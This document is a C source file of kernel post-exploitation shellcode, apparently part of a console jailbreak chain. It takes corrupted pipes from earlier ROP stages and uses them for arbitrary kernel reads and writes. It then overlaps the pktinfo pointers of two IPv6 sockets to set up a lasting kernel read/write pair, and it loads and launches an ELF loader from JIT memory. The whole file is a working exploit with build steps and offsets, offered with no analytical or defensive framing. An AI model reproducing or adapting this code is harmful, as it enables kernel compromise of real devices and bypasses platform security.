/*
 * post_esc_nkexp.c — Post-escalation shellcode: pipe R/W, no sysctl.
 *
 * Receives already-crossed pipes from ROP stages. Uses pipe-based kernel
 * R/W for all kernel access (like wobkot). Sysctl OIDs are restored
 * before this shellcode runs.
 *
 * Build (must use -O1, NOT -O2 — GCC -O2 miscompiles setsockopt buffer ptrs):
 *   gcc -nostdlib -fPIC -fno-stack-protector -fcf-protection=none -O1 \
 *       -c post_esc_nkexp.c -o post_esc_nkexp.o
 *   ld -T flat.ld -r post_esc_nkexp.o -o post_esc_nkexp_flat.o
 *   objcopy -O binary -j .text post_esc_nkexp_flat.o post_esc_nkexp.bin
 *
 * Args layout (byte offsets from args pointer):
 *   +0x00: fn_read             +0x08: fn_write
 *   +0x10: fn_pipe2            +0x18: fn_aio_cancel
 *   +0x20: fn_close            +0x28: fn_memcpy
 *   +0x30: fn_socket           +0x38: fn_setsockopt
 *   +0x40: fn_jitshm_create    +0x48: fn_mmap
 *   +0x50: fn_pthread_create   +0x58: fn_pthread_join
 *   +0x60: fn_dlsym (void*)    +0x68: kernel_data_base
 *   +0x70: master_rd (i32)     +0x74: master_wr (i32)
 *   +0x78: victim_rd (i32)     +0x7C: victim_wr (i32)
 *   +0x80: fd_ptr (u64)        +0x88: fproc (u64)
 *   +0x90: aio_off (u32)       +0x94: w_off (u32)
 *   +0x98: elfldr_staging (u64) +0xA0: elfldr_size (u32)
 *   +0xA8: fn_ioctl            +0xB0: nids (u32)  +0xB4: nfds (u32)
 *   +0xB8: data[] — cleanup_ids[nids], cleanup_fds[nfds], then output
 *
 * Output (at end of data[]):
 *   +0x00: zeroed (i32)     +0x04: aio_cancel_rv (i32)
 *   +0x08: fds_closed (i32) +0x0C: elfldr_rv (i32)
 *   +0x10: status (i32)     +0x14: thread_handle_lo (i32)
 *   +0x18: diag: pktinfo_readback (u64)
 *   +0x20: diag: pktinfo_expected (u64)
 */
#include <stdint.h>
#include <stddef.h>

typedef int64_t (*read_fn_t)(int, void *, uint64_t);
typedef int64_t (*write_fn_t)(int, const void *, uint64_t);
typedef int (*pipe2_fn_t)(int *, int);
typedef int (*close_fn_t)(int);
typedef int (*aio_fn_t)(uint32_t *, int, uint32_t *);
typedef void *(*memcpy_fn_t)(void *, const void *, uint64_t);
typedef int (*socket_fn_t)(int, int, int);
typedef int (*setsockopt_fn_t)(int, int, int, const void *, int);
typedef int (*jitshm_fn_t)(const char *, uint64_t, int);
typedef void *(*mmap_fn_t)(void *, uint64_t, int, int, int, uint64_t);
typedef int (*pthread_create_fn_t)(uint64_t *, void *, void *, void *, const char *);
typedef int (*pthread_join_fn_t)(uint64_t, void **);

#define FDS 0x30
#define PAGE_SIZE 0x4000

#define AF_INET6 28
#define SOCK_DGRAM 2
#define IPPROTO_IPV6 41
#define IPV6_2292PKTOPTIONS 25
#define IPV6_PKTINFO 46
#define IPV6_TCLASS 61

typedef struct {
    void *dlsym;
    int *rwpipe;
    int *rwpair;
    uintptr_t pipe_f_data;
    uintptr_t kernel_data_base;
    int *payloadout;
} elfldr_args_t;


/* ── Pipe-based kernel R/W ── */

typedef struct {
    uint32_t cnt;
    uint32_t in;
    uint32_t out;
    uint32_t size;
    uint64_t buffer;
} pipebuf_t;

static int flush_pipe(read_fn_t rfn, write_fn_t wfn,
                      int mrd, int mwr, pipebuf_t *c) {
    if (wfn(mwr, c, sizeof(*c)) != sizeof(*c)) return -1;
    if (rfn(mrd, c, sizeof(*c)) != sizeof(*c)) return -1;
    return 0;
}

static uint64_t pkr64(read_fn_t rfn, write_fn_t wfn,
                      int mrd, int mwr, int vrd, uint64_t addr) {
    pipebuf_t c = {8, 0, 0, PAGE_SIZE, addr};
    uint64_t val = 0;
    if (flush_pipe(rfn, wfn, mrd, mwr, &c)) return 0;
    rfn(vrd, &val, 8);
    return val;
}

static uint32_t pkr32(read_fn_t rfn, write_fn_t wfn,
                      int mrd, int mwr, int vrd, uint64_t addr) {
    pipebuf_t c = {4, 0, 0, PAGE_SIZE, addr};
    uint32_t val = 0;
    if (flush_pipe(rfn, wfn, mrd, mwr, &c)) return 0;
    rfn(vrd, &val, 4);
    return val;
}

static void pkw32(read_fn_t rfn, write_fn_t wfn,
                  int mrd, int mwr, int vwr,
                  uint64_t addr, uint32_t val) {
    pipebuf_t c = {4, 0, 0, PAGE_SIZE, addr};
    if (flush_pipe(rfn, wfn, mrd, mwr, &c)) return;
    wfn(vwr, &val, 4);
}


/* ── Pipe-based kw32 batch + verify read ──
 * Standalone entry point for OID restore from ROP stages.
 * Args: +0x00 fn_read, +0x08 fn_write,
 *       +0x10 mrd, +0x14 mwr, +0x18 vrd, +0x1C vwr,
 *       +0x20 verify_addr (u64)
 *       +0x28 count (u32)
 *       +0x30 pairs[count]: { addr (u64), value (u32), pad (u32) } x count
 * Output at +0x30 + count*16:
 *       +0x00 verify_val (u64), +0x08 written (i32), +0x0C status (i32) */
int pipe_kw32_batch(void *arg) {
    uint8_t *a = (uint8_t *)arg;
    read_fn_t rfn   = *(read_fn_t *)(a + 0x00);
    write_fn_t wfn  = *(write_fn_t *)(a + 0x08);
    int mrd = *(int32_t *)(a + 0x10);
    int mwr = *(int32_t *)(a + 0x14);
    int vrd = *(int32_t *)(a + 0x18);
    int vwr = *(int32_t *)(a + 0x1C);
    uint64_t verify_addr = *(uint64_t *)(a + 0x20);
    uint32_t count  = *(uint32_t *)(a + 0x28);

    uint8_t *pairs = a + 0x30;
    uint8_t *out   = pairs + count * 16;
    *(int32_t *)(out + 0x0C) = -1;

    int written = 0;
    for (uint32_t i = 0; i < count; i++) {
        uint64_t addr = *(uint64_t *)(pairs + i * 16);
        uint32_t val  = *(uint32_t *)(pairs + i * 16 + 8);
        pkw32(rfn, wfn, mrd, mwr, vwr, addr, val);
        written++;
    }
    *(int32_t *)(out + 0x08) = written;

    uint64_t vval = pkr64(rfn, wfn, mrd, mwr, vrd, verify_addr);
    *(uint64_t *)(out + 0x00) = vval;
    *(int32_t *)(out + 0x0C) = 0;
    return 0;
}


/* ── ELF loader ── */

static uintptr_t load_elfldr_elf(
    uint8_t *elf, uint32_t elf_size,
    jitshm_fn_t jitshm_create, mmap_fn_t mmap_fn,
    memcpy_fn_t mcpy, uint64_t *out_entry)
{
    typedef struct { uint8_t i[16]; uint16_t t,m; uint32_t v; uint64_t entry,phoff,shoff; uint32_t f; uint16_t es,ps,pn,ss,sn,si; } EH;
    typedef struct { uint32_t type,flags; uint64_t offset,vaddr,paddr,filesz,memsz,align; } PH;
    typedef struct { uint32_t n,type; uint64_t fl,addr,offset,size; uint32_t l,i; uint64_t al,entsz; } SH;
    typedef struct { uint64_t offset,info; int64_t addend; } RE;

    EH *eh = (EH *)elf;
    PH *ph = (PH *)(elf + eh->phoff);
    SH *sh = (SH *)(elf + eh->shoff);

    uint64_t min_va = (uint64_t)-1, max_va = 0;
    for (int i = 0; i < eh->pn; i++) {
        if (ph[i].type != 1) continue;
        if (ph[i].vaddr < min_va) min_va = ph[i].vaddr;
        uint64_t end = ph[i].vaddr + ph[i].memsz;
        if (end > max_va) max_va = end;
    }
    min_va &= ~(uint64_t)(PAGE_SIZE - 1);
    max_va = (max_va + PAGE_SIZE - 1) & ~(uint64_t)(PAGE_SIZE - 1);
    uint64_t total = max_va - min_va;

    char empty = 0;
    int jit_fd = jitshm_create(&empty, total, 7);
    if (jit_fd < 0) return 0;
    uintptr_t jit_base = (uintptr_t)mmap_fn(0, total, 7, 1, jit_fd, 0);
    if (!jit_base || jit_base == (uintptr_t)-1) return 0;

    for (int i = 0; i < eh->pn; i++) {
        if (ph[i].type != 1 || !ph[i].filesz) continue;
        mcpy((void *)(jit_base + ph[i].vaddr - min_va),
             elf + ph[i].offset, ph[i].filesz);
    }

    for (int i = 0; i < eh->sn; i++) {
        if (sh[i].type != 4) continue;
        RE *re = (RE *)(elf + sh[i].offset);
        int cnt = sh[i].size / sizeof(RE);
        for (int j = 0; j < cnt; j++) {
            if ((re[j].info & 0xFFFFFFFF) == 8)
                *(uint64_t *)(jit_base + re[j].offset - min_va) =
                    jit_base + re[j].addend - min_va;
        }
    }

    *out_entry = jit_base + eh->entry - min_va;
    return jit_base;
}


/* ── Main entry ── */

int mega3(void *args) {
    uint8_t *a = (uint8_t *)args;

    read_fn_t  rfn = *(read_fn_t *)(a + 0x00);
    write_fn_t wfn = *(write_fn_t *)(a + 0x08);
    aio_fn_t   ac  = *(aio_fn_t *)(a + 0x18);
    close_fn_t cl  = *(close_fn_t *)(a + 0x20);
    int mrd = *(int32_t *)(a + 0x70);
    int mwr = *(int32_t *)(a + 0x74);
    int vrd = *(int32_t *)(a + 0x78);
    int vwr = *(int32_t *)(a + 0x7C);
    uint64_t fproc   = *(uint64_t *)(a + 0x88);
    uint32_t aio_off = *(uint32_t *)(a + 0x90);
    uint32_t w_off   = *(uint32_t *)(a + 0x94);
    uint32_t nids = *(uint32_t *)(a + 0xB0);
    uint32_t nfds = *(uint32_t *)(a + 0xB4);
    uint32_t *ids     = (uint32_t *)(a + 0xB8);
    uint32_t *fds_arr = ids + nids;
    uint8_t  *out     = (uint8_t *)(fds_arr + nfds);

    *(int32_t *)(out + 0x10) = -1;

    /* ── AIO waiter cleanup (pipe R/W) ── */
    uint64_t at = pkr64(rfn, wfn, mrd, mwr, vrd, fproc + aio_off);
    int zeroed = 0;
    for (uint32_t i = 0; i < nids; i++) {
        uint32_t aid = ids[i];
        uint64_t bk = pkr64(rfn, wfn, mrd, mwr, vrd,
                            at + (aid % 0x2000) / 0x80 * 8);
        if (!bk) continue;
        uint64_t en = pkr64(rfn, wfn, mrd, mwr, vrd,
                            bk + (aid % 0x80) * 0x30 + 0x10);
        if (!en) continue;
        uint64_t ba = pkr64(rfn, wfn, mrd, mwr, vrd, en + 0x10);
        if (!ba) continue;
        uint64_t w = pkr64(rfn, wfn, mrd, mwr, vrd, ba + w_off);
        if (w) {
            pkw32(rfn, wfn, mrd, mwr, vwr, ba + w_off, 0);
            pkw32(rfn, wfn, mrd, mwr, vwr, ba + w_off + 4, 0);
            zeroed++;
        }
    }
    *(int32_t *)(out + 0x00) = zeroed;
    *(int32_t *)(out + 0x04) = ac(ids, nids, ids);
    int closed = 0;
    for (uint32_t i = 0; i < nfds; i++) { cl(fds_arr[i]); closed++; }
    *(int32_t *)(out + 0x08) = closed;

    /* ── IPv6 socket R/W pair for elfldr ── */
    socket_fn_t     lk_socket     = *(socket_fn_t *)(a + 0x30);
    setsockopt_fn_t lk_setsockopt = *(setsockopt_fn_t *)(a + 0x38);
    pipe2_fn_t      p2            = *(pipe2_fn_t *)(a + 0x10);
    int rwpair[2], rwpipe[2];

    rwpair[0] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if (rwpair[0] < 0) { *(int32_t *)(out + 0x10) = -20; return -20; }

    volatile uint8_t cmsg[24];
    for (int i = 0; i < 24; i++) cmsg[i] = 0;
    cmsg[0] = 20;  cmsg[4] = IPPROTO_IPV6;  cmsg[8] = IPV6_TCLASS;
    void *cmsg_p;
    __asm__ volatile("lea %1, %0" : "=r"(cmsg_p) : "m"(cmsg));
    int sr = lk_setsockopt(rwpair[0], IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsg_p, 24);
    if (sr != 0) { *(int32_t *)(out + 0x0C) = sr; *(int32_t *)(out + 0x10) = -22; return -22; }

    rwpair[1] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if (rwpair[1] < 0) { *(int32_t *)(out + 0x10) = -21; return -21; }

    volatile uint8_t pktinfo[20];
    for (int i = 0; i < 20; i++) pktinfo[i] = 0;
    void *pktinfo_p;
    __asm__ volatile("lea %1, %0" : "=r"(pktinfo_p) : "m"(pktinfo));
    sr = lk_setsockopt(rwpair[1], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_p, 20);
    if (sr != 0) { *(int32_t *)(out + 0x0C) = sr; *(int32_t *)(out + 0x10) = -23; return -23; }

    if (p2(rwpipe, 0) != 0) { *(int32_t *)(out + 0x10) = -24; return -24; }

    /* Re-derive ofiles from fd_ptr via pipe R/W. The fd table may have
     * been reallocated after the AIO fd close above. */
    uint64_t fd_ptr = *(uint64_t *)(a + 0x80);
    uint64_t fdt = pkr64(rfn, wfn, mrd, mwr, vrd, fd_ptr);
    uint64_t ofiles = fdt + 8;

    /* ── fhold rwpair sockets (pipe R/W) ── */
    for (int i = 0; i < 2; i++) {
        uint64_t fp = pkr64(rfn, wfn, mrd, mwr, vrd,
                            ofiles + rwpair[i] * FDS);
        uint32_t cnt = pkr32(rfn, wfn, mrd, mwr, vrd, fp + 0x28);
        pkw32(rfn, wfn, mrd, mwr, vwr, fp + 0x28, cnt + 1);
    }

    /* ── Overlap pktinfo pointers (pipe R/W) ── */
    uint64_t master_opts, victim_opts;
    for (int i = 0; i < 2; i++) {
        uint64_t fp   = pkr64(rfn, wfn, mrd, mwr, vrd, ofiles + rwpair[i] * FDS);
        uint64_t so   = pkr64(rfn, wfn, mrd, mwr, vrd, fp);
        uint64_t pcb  = pkr64(rfn, wfn, mrd, mwr, vrd, so + 0x18);
        uint64_t opts = pkr64(rfn, wfn, mrd, mwr, vrd, pcb + 0x120);
        if (i == 0) master_opts = opts; else victim_opts = opts;
    }
    pkw32(rfn, wfn, mrd, mwr, vwr, master_opts + 0x10, (uint32_t)(victim_opts + 0x10));
    pkw32(rfn, wfn, mrd, mwr, vwr, master_opts + 0x14, (uint32_t)((victim_opts + 0x10) >> 32));
    pkw32(rfn, wfn, mrd, mwr, vwr, master_opts + 0xC0, 0x13370000);

    /* Verify pktinfo overlap */
    uint64_t check_pkt = pkr64(rfn, wfn, mrd, mwr, vrd, master_opts + 0x10);
    uint32_t check_magic = pkr32(rfn, wfn, mrd, mwr, vrd, master_opts + 0xC0);
    *(uint64_t *)(out + 0x18) = check_pkt;
    *(uint64_t *)(out + 0x20) = victim_opts + 0x10;
    if (check_pkt != victim_opts + 0x10) {
        *(int32_t *)(out + 0x10) = -50;
        return -50;
    }
    if (check_magic != 0x13370000) {
        *(int32_t *)(out + 0x10) = -51;
        return -51;
    }

    uint64_t rpipe_fp = pkr64(rfn, wfn, mrd, mwr, vrd, ofiles + rwpipe[0] * FDS);
    uint64_t rpipe_f_data = pkr64(rfn, wfn, mrd, mwr, vrd, rpipe_fp);

    /* ── JIT + load elfldr ELF ── */
    memcpy_fn_t     mcpy          = *(memcpy_fn_t *)(a + 0x28);
    jitshm_fn_t     jitshm_create = *(jitshm_fn_t *)(a + 0x40);
    mmap_fn_t       mmap_fn       = *(mmap_fn_t *)(a + 0x48);
    uint8_t        *elfldr_staging = (uint8_t *)*(uint64_t *)(a + 0x98);
    uint32_t        elfldr_size   = *(uint32_t *)(a + 0xA0);

    uint64_t entry_addr = 0;
    if (!load_elfldr_elf(elfldr_staging, elfldr_size,
                         jitshm_create, mmap_fn, mcpy, &entry_addr))
        { *(int32_t *)(out + 0x10) = -10; return -10; }

    /* ── Spawn elfldr + join ── */
    pthread_create_fn_t pt_create = *(pthread_create_fn_t *)(a + 0x50);
    pthread_join_fn_t   pt_join   = *(pthread_join_fn_t *)(a + 0x58);
    void           *fn_dlsym      = *(void **)(a + 0x60);
    uint64_t        kernel_data_base = *(uint64_t *)(a + 0x68);

    int payloadout = 0;
    elfldr_args_t elfldr_args = {
        .dlsym = fn_dlsym,
        .rwpipe = rwpipe,
        .rwpair = rwpair,
        .pipe_f_data = rpipe_f_data,
        .kernel_data_base = kernel_data_base,
        .payloadout = &payloadout,
    };
    uint64_t thread_handle = 0;
    int pcr = pt_create(&thread_handle, 0, (void *)entry_addr, &elfldr_args, 0);
    if (pcr != 0) { *(int32_t *)(out + 0x0C) = pcr; *(int32_t *)(out + 0x10) = -30; return -30; }

    void *thread_rv = 0;
    pt_join(thread_handle, &thread_rv);
    *(int32_t *)(out + 0x0C) = (int32_t)(int64_t)thread_rv;
    *(int32_t *)(out + 0x14) = (int32_t)(thread_handle & 0xFFFFFFFF);

    *(int32_t *)(out + 0x10) = 0;
    return 0;
}
